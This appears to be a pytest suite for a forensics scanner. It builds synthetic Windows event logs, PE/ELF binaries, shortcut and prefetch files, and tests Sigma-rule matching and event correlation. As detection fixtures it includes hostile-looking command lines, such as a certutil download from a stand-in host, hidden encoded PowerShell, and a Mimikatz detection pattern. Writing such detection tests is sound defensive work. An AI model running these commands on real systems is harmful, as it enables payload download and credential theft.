"""Wave 5 Forensics deepening tests: EVTX/binary artifacts, Sigma engine, correlation."""
from __future__ import annotations

import base64
import json
import os
import struct
from datetime import datetime, timezone
from pathlib import Path

import pytest

from app.models import RipReport, RipperSettings, Severity

FIXTURES = Path(__file__).resolve().parent / "fixtures" / "forensics"


def kinds(findings):
    return {f.metadata.get("kind") for f in findings}


def check_ids(findings):
    return {f.metadata.get("check_id") for f in findings}


def _filetime_from_dt(dt: datetime) -> int:
    epoch = datetime(1601, 1, 1, tzinfo=timezone.utc)
    return int((dt - epoch).total_seconds() * 10_000_000)


# ----------------------------------------------------------------- builders
def _build_evtx_bytes(records: list[dict]) -> bytes:
    """Build a minimal valid Windows EVTX binary with BinXML records."""
    # File header: 0x1000 bytes (header_size=0x80)
    header = bytearray(0x1000)
    header[0:8] = b"ElfFile\x00"
    struct.pack_into("<QQQ", header, 8, 0, max(0, len(records) - 1), 1)
    struct.pack_into("<I", header, 0x20, 0x80)   # header_size
    struct.pack_into("<HH", header, 0x24, 1, 3)  # minor=1, major=3
    struct.pack_into("<H", header, 0x28, 0x1000) # header_block_size
    struct.pack_into("<H", header, 0x2A, 1)      # chunk_count
    struct.pack_into("<I", header, 0x78, 0)      # flags

    # Chunk: 0x10000 bytes
    chunk = bytearray(0x10000)
    chunk[0:8] = b"ElfChnk\x00"
    struct.pack_into("<QQQQ", chunk, 8, 0, max(0, len(records) - 1), 0, max(0, len(records) - 1))
    struct.pack_into("<I", chunk, 0x28, 0x80)  # header_size

    def _encode_binxml_event(rec: dict, chunk_base: int) -> bytes:
        # Build a spec-compliant BinXML fragment with chunk-relative name offsets
        buf = bytearray()
        buf += bytes([0x0F, 0x01, 0x01, 0x00])  # FragmentHeader (maj=1, min=1, flags=0)

        def _write_name(name: str) -> None:
            enc = name.encode("utf-16le")
            buf.extend(struct.pack("<H", 0))  # hash
            buf.extend(struct.pack("<H", len(name)))
            buf.extend(enc + b"\x00\x00")

        def _open_el(name: str, attrs: list[tuple[str, str]] | None = None, has_children: bool = True) -> None:
            has_attr = bool(attrs)
            buf.append(0x41 if has_attr else 0x01)
            buf.extend(struct.pack("<H", 0xFFFF))  # dependency id
            buf.extend(struct.pack("<I", 0))       # placeholder element size
            name_off = chunk_base + len(buf) + 4   # chunk-relative offset of inline name
            buf.extend(struct.pack("<I", name_off))
            _write_name(name)
            if has_attr:
                attr_size_pos = len(buf)
                buf.extend(struct.pack("<I", 0))
                for aname, aval in attrs or []:
                    buf.append(0x06)  # Attribute token (no more)
                    aname_off = chunk_base + len(buf) + 4
                    buf.extend(struct.pack("<I", aname_off))
                    _write_name(aname)
                    buf.append(0x05)  # Value token
                    buf.append(0x01)  # StringType UTF-16LE
                    buf.extend(struct.pack("<H", len(aval)))
                    buf.extend(aval.encode("utf-16le"))
                struct.pack_into("<I", buf, attr_size_pos, len(buf) - attr_size_pos - 4)
            buf.append(0x02 if has_children else 0x03)  # CloseStartElement / CloseEmptyElement

        def _value_str(val: str) -> None:
            buf.append(0x05)  # Value
            buf.append(0x01)  # UTF-16LE string
            buf.extend(struct.pack("<H", len(val)))
            buf.extend(val.encode("utf-16le"))

        def _close_el() -> None:
            buf.append(0x04)  # CloseElement

        _open_el("Event")
        _open_el("System")
        _open_el("Provider", [("Name", rec.get("provider", "Microsoft-Windows-Security-Auditing"))], has_children=False)
        _open_el("EventID")
        buf.append(0x05)
        buf.append(0x06)  # UInt16
        buf.extend(struct.pack("<H", int(rec["event_id"])))
        _close_el()
        _open_el("TimeCreated", [("SystemTime", rec["time"])], has_children=False)
        _open_el("Computer")
        _value_str(rec.get("computer", "HOST-01"))
        _close_el()
        _open_el("Channel")
        _value_str(rec.get("channel", "Security"))
        _close_el()
        _close_el()  # /System

        _open_el("EventData")
        for k, v in (rec.get("data") or {}).items():
            _open_el("Data", [("Name", str(k))])
            _value_str(str(v))
            _close_el()
        _close_el()  # /EventData
        _close_el()  # /Event
        buf.append(0x00)  # EOF
        return bytes(buf)

    offset = 0x200
    last_record_off = 0
    for idx, rec in enumerate(records, start=1):
        payload = _encode_binxml_event(rec, offset + 24)
        rec_size = 24 + len(payload) + 4
        # Pad to 8-byte boundary
        pad = (8 - (rec_size % 8)) % 8
        total = rec_size + pad
        rec_bytes = bytearray(total)
        struct.pack_into("<IIQQ", rec_bytes, 0, 0x00002A2A, total, idx, _filetime_from_dt(
            datetime.fromisoformat(rec["time"].replace("Z", "+00:00"))))
        rec_bytes[24:24 + len(payload)] = payload
        struct.pack_into("<I", rec_bytes, total - 4, total)
        last_record_off = offset
        chunk[offset:offset + total] = rec_bytes
        offset += total

    struct.pack_into("<II", chunk, 0x2C, last_record_off, offset)
    return bytes(header) + bytes(chunk)


def _build_pe_bytes(
    sections: list[tuple[str, bytes, int, int]],
    *,
    timestamp: int = 1735689600,
    dll_characteristics: int = 0x0160,
    overlay: bytes = b"",
) -> bytes:
    """Build a minimal synthetic PE32+ binary.
    sections: list of (name, raw_data, virtual_size, characteristics).
    """
    pe_offset = 0x80
    num_sec = len(sections)
    opt_size = 0xF0
    headers_raw = pe_offset + 4 + 20 + opt_size + num_sec * 40
    headers_aligned = ((headers_raw + 0x1FF) // 0x200) * 0x200
    buf = bytearray(headers_aligned)
    buf[0:2] = b"MZ"
    struct.pack_into("<I", buf, 0x3C, pe_offset)
    buf[pe_offset:pe_offset + 4] = b"PE\x00\x00"
    coff = pe_offset + 4
    struct.pack_into("<HHIIIHH", buf, coff, 0x8664, num_sec, timestamp, 0, 0, opt_size, 0x0022)
    opt = coff + 20
    struct.pack_into("<H", buf, opt, 0x20B)       # PE32+
    struct.pack_into("<I", buf, opt + 16, 0x1000) # AddressOfEntryPoint
    struct.pack_into("<I", buf, opt + 60, headers_aligned)
    struct.pack_into("<H", buf, opt + 68, 3)      # Console subsystem
    struct.pack_into("<H", buf, opt + 70, dll_characteristics)

    sec_table = opt + opt_size
    cur_raw = headers_aligned
    cur_rva = 0x1000
    body = bytearray()
    for i, (name, raw, vsize, chars) in enumerate(sections):
        off = sec_table + i * 40
        buf[off:off + 8] = name.encode("ascii")[:8].ljust(8, b"\x00")
        raw_aligned = raw + b"\x00" * ((0x200 - (len(raw) % 0x200)) % 0x200) if raw else b""
        struct.pack_into("<IIIIIIHHI", buf, off + 8,
                         max(vsize, len(raw)), cur_rva, len(raw_aligned),
                         cur_raw if raw_aligned else 0,
                         0, 0, 0, 0, chars)
        body.extend(raw_aligned)
        cur_raw += len(raw_aligned)
        cur_rva += ((max(vsize, len(raw_aligned), 0x1000) + 0xFFF) // 0x1000) * 0x1000
    return bytes(buf) + bytes(body) + overlay


def _build_elf_bytes(*, exec_stack: bool = False, rwx_section: bool = False) -> bytes:
    """Build a minimal synthetic ELF64 binary."""
    ehdr_size = 64
    phoff = 64
    phentsize = 56
    phnum = 1
    shoff = phoff + phentsize
    shentsize = 64
    shnum = 3  # NULL, .text, .shstrtab
    shstrtab = b"\x00.text\x00.shstrtab\x00"
    strtab_off = shoff + shentsize * shnum
    total = strtab_off + len(shstrtab)
    buf = bytearray(total)
    buf[0:4] = b"\x7fELF"
    buf[4] = 2  # ELFCLASS64
    buf[5] = 1  # little-endian
    buf[6] = 1  # version
    struct.pack_into("<HHIQQQIHHHHHH", buf, 16,
                     2, 62, 1, 0x401000, phoff, shoff, 0,
                     ehdr_size, phentsize, phnum, shentsize, shnum, 2)
    # PT_GNU_STACK program header
    p_flags = 7 if exec_stack else 6  # PF_R|PF_W|(PF_X)
    struct.pack_into("<IIQQQQQQ", buf, phoff, 0x6474E551, p_flags, 0, 0, 0, 0, 0, 16)
    # Section 1: .text
    sh_flags = 0x7 if rwx_section else 0x6  # SHF_WRITE|SHF_ALLOC|SHF_EXECINSTR
    struct.pack_into("<IIQQQQIIQQ", buf, shoff + shentsize,
                     1, 1, sh_flags, 0x401000, 0, 0, 0, 0, 16, 0)
    # Section 2: .shstrtab
    struct.pack_into("<IIQQQQIIQQ", buf, shoff + shentsize * 2,
                     7, 3, 0, 0, strtab_off, len(shstrtab), 0, 0, 1, 0)
    buf[strtab_off:strtab_off + len(shstrtab)] = shstrtab
    return bytes(buf)


def _build_lnk_bytes(args: str = "", rel_path: str = "", show_cmd: int = 1, working_dir: str = "") -> bytes:
    """Build a minimal synthetic Windows Shell Link (.lnk)."""
    header = bytearray(76)
    struct.pack_into("<I", header, 0, 0x4C)
    # CLSID 00021401-0000-0000-C000-000000000046
    header[4:20] = bytes.fromhex("0114020000000000c000000000000046")
    flags = 0x80  # IsUnicode
    if rel_path:
        flags |= 0x08  # HasRelativePath
    if working_dir:
        flags |= 0x10  # HasWorkingDir
    if args:
        flags |= 0x20  # HasArguments
    struct.pack_into("<I", header, 20, flags)
    ft = _filetime_from_dt(datetime(2026, 12, 1, 10, 0, tzinfo=timezone.utc))
    struct.pack_into("<QQQ", header, 28, ft, ft, ft)
    struct.pack_into("<I", header, 60, show_cmd)

    def _cnt_str(s: str) -> bytes:
        return struct.pack("<H", len(s)) + s.encode("utf-16le")

    body = bytearray()
    if rel_path:
        body.extend(_cnt_str(rel_path))
    if working_dir:
        body.extend(_cnt_str(working_dir))
    if args:
        body.extend(_cnt_str(args))
    return bytes(header) + bytes(body)


def _build_prefetch_bytes(exe_name: str, run_count: int = 3) -> bytes:
    """Build a minimal synthetic uncompressed Windows Prefetch v26 (Win8.1)."""
    buf = bytearray(0x100)
    struct.pack_into("<I", buf, 0, 26)
    buf[4:8] = b"SCCA"
    struct.pack_into("<I", buf, 0x0C, len(buf))
    enc = exe_name.encode("utf-16le")[:58]
    buf[0x10:0x10 + len(enc)] = enc
    struct.pack_into("<I", buf, 0x4C, 0xDEADBEEF)
    ft = _filetime_from_dt(datetime(2026, 12, 1, 10, 0, tzinfo=timezone.utc))
    struct.pack_into("<Q", buf, 0x80, ft)
    struct.pack_into("<I", buf, 0xD0, run_count)
    return bytes(buf)


# ==================================================================== EVTX
def test_evtx_binary_parsing_and_findings():
    from app.forensics_evtx import analyze_evtx_events, parse_evtx_bytes

    data = _build_evtx_bytes([
        {
            "event_id": 4688,
            "time": "2026-12-01T10:00:00Z",
            "computer": "WS01",
            "data": {
                "SubjectUserName": "bob",
                "NewProcessName": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                "CommandLine": "powershell.exe -EncodedCommand ZQBjAGgAbwA=",
            },
        },
        {
            "event_id": 1102,
            "time": "2026-12-01T10:10:00Z",
            "computer": "WS01",
            "data": {"SubjectUserName": "bob"},
        },
        {
            "event_id": 4732,
            "time": "2026-12-01T10:05:00Z",
            "computer": "DC01",
            "data": {
                "SubjectUserName": "bob",
                "TargetUserName": "Administrators",
                "MemberName": "CN=evil,CN=Users,DC=corp,DC=invalid",
            },
        },
    ])
    parsed = parse_evtx_bytes(data, source="security.evtx")
    assert parsed.errors == []
    assert len(parsed.events) == 3
    assert parsed.events[0].fields["EventID"] == "4688"
    assert parsed.events[0].host == "WS01"
    assert parsed.events[1].kind == "log_cleared"
    findings = analyze_evtx_events(parsed.events)
    assert "evtx-suspicious-process-exec" in kinds(findings)
    assert "evtx-log-cleared" in kinds(findings)
    assert "evtx-privileged-group-change" in kinds(findings)
    assert all(f.tier == "observed" for f in findings)
    assert all(f.confidence != "VERIFIED" for f in findings)


def test_evtx_xml_attack_and_clean_trap():
    from app.forensics_evtx import analyze_evtx_events, parse_evtx_xml

    bad = parse_evtx_xml((FIXTURES / "evtx_attack.xml").read_text(encoding="utf-8"),
                         source="evtx_attack.xml")
    assert bad.errors == []
    assert len(bad.events) == 7
    found = kinds(analyze_evtx_events(bad.events))
    assert "evtx-suspicious-process-exec" in found
    assert "evtx-account-created" in found
    assert "evtx-privileged-group-change" in found
    assert "evtx-service-installed" in found
    assert "evtx-powershell-script-block" in found
    assert "evtx-process-access-lsass" in found
    assert "evtx-log-cleared" in found

    clean = parse_evtx_xml((FIXTURES / "evtx_clean.xml").read_text(encoding="utf-8"),
                           source="evtx_clean.xml")
    assert clean.errors == []
    assert analyze_evtx_events(clean.events) == []


def test_evtx_xml_xxe_refused_and_corrupt_binary_safe():
    from app.forensics_evtx import parse_evtx_bytes, parse_evtx_xml

    xxe = '<?xml version="1.0"?><!DOCTYPE x [<!ENTITY a "b">]><Events/>'
    res = parse_evtx_xml(xxe, source="xxe.xml")
    assert res.events == [] and res.errors

    bad = parse_evtx_bytes(b"ElfFile\x00" + b"\x00" * 32, source="trunc.evtx")
    assert bad.events == [] and bad.errors

    bad_rec = bytearray(_build_evtx_bytes([{
        "event_id": 4688, "time": "2026-12-01T10:00:00Z", "data": {},
    }]))
    # Corrupt record declared size beyond chunk
    struct.pack_into("<I", bad_rec, 0x1000 + 0x200 + 4, 0x99999)
    res2 = parse_evtx_bytes(bytes(bad_rec), source="corrupt_rec.evtx")
    assert res2.events == []


# ========================================================= Binary Artifacts
def test_pe_binary_detectors_and_rsrc_trap():
    from app.forensics_evtx import analyze_binary_artifacts

    # Packed random-ish high entropy bytes (deterministic PRNG)
    high_entropy = bytes((i * 73 + (i >> 3) * 197 + 41) & 0xFF for i in range(4096))
    # Ensure entropy truly high using SHA256 stream
    import hashlib
    stream = bytearray()
    seed = b"wave5-entropy"
    while len(stream) < 8192:
        seed = hashlib.sha256(seed).digest()
        stream.extend(seed)
    packed_bytes = bytes(stream[:8192])

    clean_pe = _build_pe_bytes([
        (".text", b"\x90" * 1024, 1024, 0x60000020),
        (".rdata", b"hello\x00" * 64, 512, 0x40000040),
    ])
    assert analyze_binary_artifacts([{"name": "clean.exe", "bytes": clean_pe}]) == []

    # Trap: high entropy only in .rsrc (icon/PNG resource) stays silent
    rsrc_pe = _build_pe_bytes([
        (".text", b"\x90" * 1024, 1024, 0x60000020),
        (".rsrc", packed_bytes, len(packed_bytes), 0x40000040),
    ])
    assert analyze_binary_artifacts([{"name": "iconed.exe", "bytes": rsrc_pe}]) == []

    # Bad: RWX + packed .text + suspicious future timestamp + large overlay
    bad_pe = _build_pe_bytes(
        [(".UPX0", packed_bytes, len(packed_bytes), 0xE0000020)],
        timestamp=2500000000,
        overlay=b"A" * 120_000,
    )
    findings = analyze_binary_artifacts([{"name": "drop.exe", "bytes": bad_pe}])
    found = kinds(findings)
    assert "binary-pe-rwx-section" in found
    assert "binary-pe-packed-section" in found
    assert "binary-pe-suspicious-timestamp" in found
    assert "binary-pe-overlay-large" in found
    assert all(f.tier == "observed" for f in findings)


def test_elf_lnk_prefetch_detectors_and_traps():
    from app.forensics_evtx import analyze_binary_artifacts

    clean_elf = _build_elf_bytes(exec_stack=False, rwx_section=False)
    bad_elf = _build_elf_bytes(exec_stack=True, rwx_section=True)
    assert analyze_binary_artifacts([{"name": "ok.elf", "bytes": clean_elf}]) == []
    elf_found = kinds(analyze_binary_artifacts([{"name": "bad.elf", "bytes": bad_elf}]))
    assert "binary-elf-exec-stack" in elf_found
    assert "binary-elf-rwx-section" in elf_found

    clean_lnk = _build_lnk_bytes(rel_path=r"..\..\Program Files\App\app.exe", show_cmd=1)
    bad_lnk = _build_lnk_bytes(
        rel_path=r"..\..\Windows\System32\powershell.exe",
        args="-w hidden -enc ZQBjAGgAbwA=",
        show_cmd=7,
    )
    assert analyze_binary_artifacts([{"name": "app.lnk", "bytes": clean_lnk}]) == []
    lnk_found = kinds(analyze_binary_artifacts([{"name": "invoice.lnk", "bytes": bad_lnk}]))
    assert "binary-lnk-suspicious-target" in lnk_found

    clean_pf = _build_prefetch_bytes("NOTEPAD.EXE")
    bad_pf = _build_prefetch_bytes("CERTUTIL.EXE")
    assert analyze_binary_artifacts([{"name": "NOTEPAD.EXE-12345678.pf", "bytes": clean_pf}]) == []
    pf_found = kinds(analyze_binary_artifacts([{"name": "CERTUTIL.EXE-12345678.pf", "bytes": bad_pf}]))
    assert "binary-prefetch-suspicious-exec" in pf_found


# =================================================================== Sigma
def test_sigma_engine_yaml_modifiers_conditions_aggregation():
    from app.forensics import ForensicEvent
    from app.forensics_sigma import evaluate_sigma_rules, load_sigma_rules

    rules, errors = load_sigma_rules((FIXTURES / "sigma_rules.yml").read_text(encoding="utf-8"))
    assert errors == []
    assert len(rules) == 3

    events = [
        # Match rule 1 (encoded PS)
        ForensicEvent(
            kind="exec",
            ts=datetime(2026, 12, 1, 10, 0, tzinfo=timezone.utc),
            source="sysmon.evtx",
            line_no=1,
            actor="alice",
            host="WS01",
            message="powershell -enc ZQBjAGgAbwA=",
            fields={
                "EventID": "1",
                "Image": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                "CommandLine": "powershell.exe -enc ZQBjAGgAbwA=",
            },
        ),
        # Suppressed by filter_benign (Get-Date)
        ForensicEvent(
            kind="exec",
            ts=datetime(2026, 12, 1, 10, 1, tzinfo=timezone.utc),
            source="sysmon.evtx",
            line_no=2,
            actor="alice",
            host="WS01",
            message="powershell -enc Get-Date",
            fields={
                "EventID": "1",
                "Image": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                "CommandLine": "powershell.exe -enc Get-Date",
            },
        ),
        # Match rule 2 (certutil urlcache)
        ForensicEvent(
            kind="exec",
            ts=datetime(2026, 12, 1, 10, 2, tzinfo=timezone.utc),
            source="sysmon.evtx",
            line_no=3,
            actor="alice",
            host="WS01",
            message="certutil.exe -urlcache -split -f https://bad.invalid/x.exe",
            fields={
                "EventID": "1",
                "Image": r"C:\Windows\System32\certutil.exe",
                "CommandLine": "certutil.exe -urlcache -split -f https://bad.invalid/x.exe",
            },
        ),
    ]
    # Add 4 external 4625 (triggers rule 3) + 5 internal 4625 (filtered by cidr!)
    for i in range(4):
        events.append(ForensicEvent(
            kind="auth_failure",
            ts=datetime(2026, 12, 1, 10, i, tzinfo=timezone.utc),
            source="security.evtx",
            line_no=10 + i,
            src_ip="203.0.113.55",
            host="DC01",
            fields={"EventID": "4625", "IpAddress": "203.0.113.55"},
        ))
    for i in range(5):
        events.append(ForensicEvent(
            kind="auth_failure",
            ts=datetime(2026, 12, 1, 10, i, tzinfo=timezone.utc),
            source="security.evtx",
            line_no=20 + i,
            src_ip="10.0.0.5",
            host="DC01",
            fields={"EventID": "4625", "IpAddress": "10.0.0.5"},
        ))

    findings = evaluate_sigma_rules(events, rules)
    sigma_ids = {f.metadata.get("sigma_id") for f in findings}
    assert "11111111-1111-1111-1111-111111111101" in sigma_ids
    assert "11111111-1111-1111-1111-111111111102" in sigma_ids
    assert "11111111-1111-1111-1111-111111111103" in sigma_ids
    enc = [f for f in findings if f.metadata.get("sigma_id") == "11111111-1111-1111-1111-111111111101"][0]
    assert enc.metadata["match_count"] == 1  # benign filtered out
    assert "T1059.001" in enc.metadata["attack"]
    brute = [f for f in findings if f.metadata.get("sigma_id") == "11111111-1111-1111-1111-111111111103"][0]
    assert brute.metadata["group"] == "203.0.113.55"
    assert all(f.tier == "observed" for f in findings)
    assert all(f.metadata["check_id"] == "sigma-rule-match" for f in findings)


def test_sigma_modifiers_base64_re_windash_exists_numeric():
    from app.forensics import ForensicEvent
    from app.forensics_sigma import evaluate_sigma_rules, load_sigma_rules

    payload = base64.b64encode("Invoke-Mimikatz".encode("utf-16le")).decode("ascii")
    rules, errors = load_sigma_rules([
        {
            "title": "B64 UTF16LE",
            "id": "r-b64",
            "level": "high",
            "detection": {"sel": {"CommandLine|base64offset|contains": "Invoke-Mimikatz"}, "condition": "sel"},
        },
        {
            "title": "Windash + Regex + Numeric + Exists",
            "id": "r-combo",
            "level": "medium",
            "detection": {
                "sel": {
                    "CommandLine|windash|contains": "-urlcache",
                    "Port|gte": 1000,
                    "Tag|exists": True,
                    "Host|re": r"^WS\d{2}$",
                },
                "condition": "sel",
            },
        },
        {
            "title": "Bad Regex Safe",
            "id": "r-badre",
            "level": "low",
            "detection": {"sel": {"CommandLine|re": "[unclosed"}, "condition": "sel"},
        },
    ])
    assert any("r-badre" in e or "regex" in e.lower() for e in errors)

    ev = [
        ForensicEvent(kind="exec", message="", fields={"CommandLine": f"pwsh -enc {payload}"}),
        ForensicEvent(kind="exec", message="", fields={
            "CommandLine": "certutil /urlcache /f x",
            "Port": 8443,
            "Tag": "suspect",
            "Host": "WS09",
        }),
    ]
    findings = evaluate_sigma_rules(ev, rules)
    sids = {f.metadata["sigma_id"] for f in findings}
    assert "r-b64" in sids
    assert "r-combo" in sids
    assert "r-badre" not in sids


def test_sigma_yaml_anchor_refused_and_logsource_trap():
    from app.forensics import ForensicEvent
    from app.forensics_sigma import evaluate_sigma_rules, load_sigma_rules

    bomb = """
title: bomb
id: r-bomb
detection:
  a: &a ["lol", "lol"]
  b: *a
  condition: b
"""
    rules, errors = load_sigma_rules(bomb)
    assert rules == [] and errors

    # Trap: process_creation rule must NOT fire on web_request event
    rules2, errs2 = load_sigma_rules([{
        "title": "Proc Only",
        "id": "r-proc",
        "level": "high",
        "logsource": {"category": "process_creation", "product": "windows"},
        "detection": {"sel": {"CommandLine|contains": "powershell"}, "condition": "sel"},
    }])
    assert errs2 == []
    web_ev = [ForensicEvent(
        kind="web_request",
        fields={"path": "/search?q=powershell", "CommandLine": "powershell"},
    )]
    assert evaluate_sigma_rules(web_ev, rules2) == []


# ============================================================= Correlation
def test_wave5_cross_source_correlations_and_traps():
    from app.forensics import analyze_forensics

    data = {
        "events": [
            # Auth failures -> privilege escalation
            {"ts": "2026-12-01T10:00:00Z", "event_id": 4625, "user": "carol", "host": "WS1", "src_ip": "203.0.113.99"},
            {"ts": "2026-12-01T10:01:00Z", "event_id": 4625, "user": "carol", "host": "WS1", "src_ip": "203.0.113.99"},
            {"ts": "2026-12-01T10:02:00Z", "event_id": 4625, "user": "carol", "host": "WS1", "src_ip": "203.0.113.99"},
            {"ts": "2026-12-01T10:08:00Z", "event_id": 4672, "user": "carol", "host": "WS1"},
            # Account created -> privileged group
            {"ts": "2026-12-01T11:00:00Z", "event_id": 4720, "SubjectUserName": "admin", "TargetUserName": "tempadm", "host": "DC1"},
            {"ts": "2026-12-01T11:05:00Z", "event_id": 4728, "SubjectUserName": "admin", "TargetUserName": "Domain Admins", "MemberName": "CN=tempadm", "host": "DC1"},
            # Exec -> persistence
            {"ts": "2026-12-01T12:00:00Z", "event_id": 4688, "host": "WS2", "user": "dave", "CommandLine": "powershell.exe -enc ZQBjAGgAbwA="},
            {"ts": "2026-12-01T12:04:00Z", "event_id": 7045, "host": "WS2", "ServiceName": "EvilSvc", "ImagePath": r"C:\Users\Public\evil.exe"},
            # Suspicious activity -> log cleared (anti-forensics)
            {"ts": "2026-12-01T12:10:00Z", "event_id": 1102, "host": "WS2", "user": "dave"},
        ],
        "logs": {
            "access.log": '203.0.113.99 - - [01/Dec/2026:10:00:00 +0000] "GET /login HTTP/1.1" 200 100 "-" "Mozilla/5.0"',
            "vpn.log": "2026-12-01T10:02:00Z host vpn: connect src_ip=203.0.113.99 user=carol",
        },
    }
    res = analyze_forensics(data, default_year=2026)
    found = kinds(res.findings)
    assert "corr-auth-fail-then-priv-esc" in found
    assert "corr-account-created-then-priv" in found
    assert "corr-exec-then-persistence" in found
    assert "corr-log-cleared-after-activity" in found
    assert "corr-ioc-shared-across-sources" in found
    assert "corr-sigma-chain" in found
    assert all(f.tier == "observed" for f in res.findings)
    assert all(f.confidence != "VERIFIED" for f in res.findings)


def test_wave5_end_to_end_paths_and_cli(tmp_path):
    from app.cli import run_cli
    from app.forensics import ForensicsScanner, analyze_forensics_paths

    evtx_path = tmp_path / "sec.evtx"
    evtx_path.write_bytes(_build_evtx_bytes([
        {
            "event_id": 4688,
            "time": "2026-12-01T10:00:00Z",
            "computer": "WS01",
            "data": {
                "SubjectUserName": "alice",
                "NewProcessName": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                "CommandLine": "powershell.exe -enc VwByAGkAdABlAA==",
            },
        },
        {
            "event_id": 1102,
            "time": "2026-12-01T10:05:00Z",
            "computer": "WS01",
            "data": {"SubjectUserName": "alice"},
        },
    ]))
    pe_path = tmp_path / "sample.exe"
    pe_path.write_bytes(_build_pe_bytes([(".text", b"\x90" * 512, 512, 0xE0000020)]))
    sigma_path = tmp_path / "custom.sigma.yml"
    sigma_path.write_text((FIXTURES / "sigma_rules.yml").read_text(encoding="utf-8"), encoding="utf-8")

    res = analyze_forensics_paths([str(evtx_path), str(pe_path), str(sigma_path)])
    found = kinds(res.findings)
    assert "evtx-suspicious-process-exec" in found
    assert "evtx-log-cleared" in found
    assert "binary-pe-rwx-section" in found
    assert "sigma-rule-match" in found
    assert res.summary["evtx_records"] == 2
    assert res.summary["binary_artifacts"] >= 1
    assert res.summary["sigma_rules"] >= 3
    assert all(f.tier == "observed" for f in res.findings)
    assert all(f.confidence != "VERIFIED" for f in res.findings)

    out_json = tmp_path / "report.json"
    rc = run_cli(["--forensics", str(tmp_path), "--json", str(out_json), "--quiet"])
    assert rc in (0, 2)
    doc = json.loads(out_json.read_text(encoding="utf-8"))
    assert doc["forensics"]["summary"]["evtx_records"] == 2
    assert all(f["tier"] == "observed" for s in doc["scans"] for f in s["findings"])
    assert all(f["confidence"] != "VERIFIED" for s in doc["scans"] for f in s["findings"])


def test_wave5_catalog_and_specialist_registry_alignment():
    from app.check_catalog import list_checks
    from app.forensics_evtx import BINARY_CHECK_IDS, EVTX_CHECK_IDS
    from app.forensics_sigma import CHECK_ID as SIGMA_CHECK_ID
    from app.models import ReconReport, ScanResult
    from app.specialist_registry import build_specialist_coverage, get_specialist

    forensics_ids = {c.id for c in list_checks("forensics")}
    corr_ids = {
        "corr-account-created-then-priv",
        "corr-auth-fail-then-priv-esc",
        "corr-exec-then-persistence",
        "corr-ioc-shared-across-sources",
        "corr-log-cleared-after-activity",
        "corr-sigma-chain",
    }
    assert set(EVTX_CHECK_IDS) <= forensics_ids
    assert set(BINARY_CHECK_IDS) <= forensics_ids
    assert SIGMA_CHECK_ID in forensics_ids
    assert corr_ids <= forensics_ids
    assert len(forensics_ids) == 103  # Wave27 forensics D4 (+48)

    spec = get_specialist("forensics")
    assert spec is not None
    assert "EVTX" in spec.input_kind and "Sigma" in spec.input_kind
    cov = build_specialist_coverage(
        ReconReport(scan_results=[ScanResult(scanner_name="forensics", findings=[])]),
        settings={"forensics_paths": ["sec.evtx"]},
    )
    row = {r["id"]: r for r in cov["modules"]}["forensics"]
    assert row["status"] == "ran"
    assert row["checks_total"] == 103  # Wave27 forensics D4 (+48)

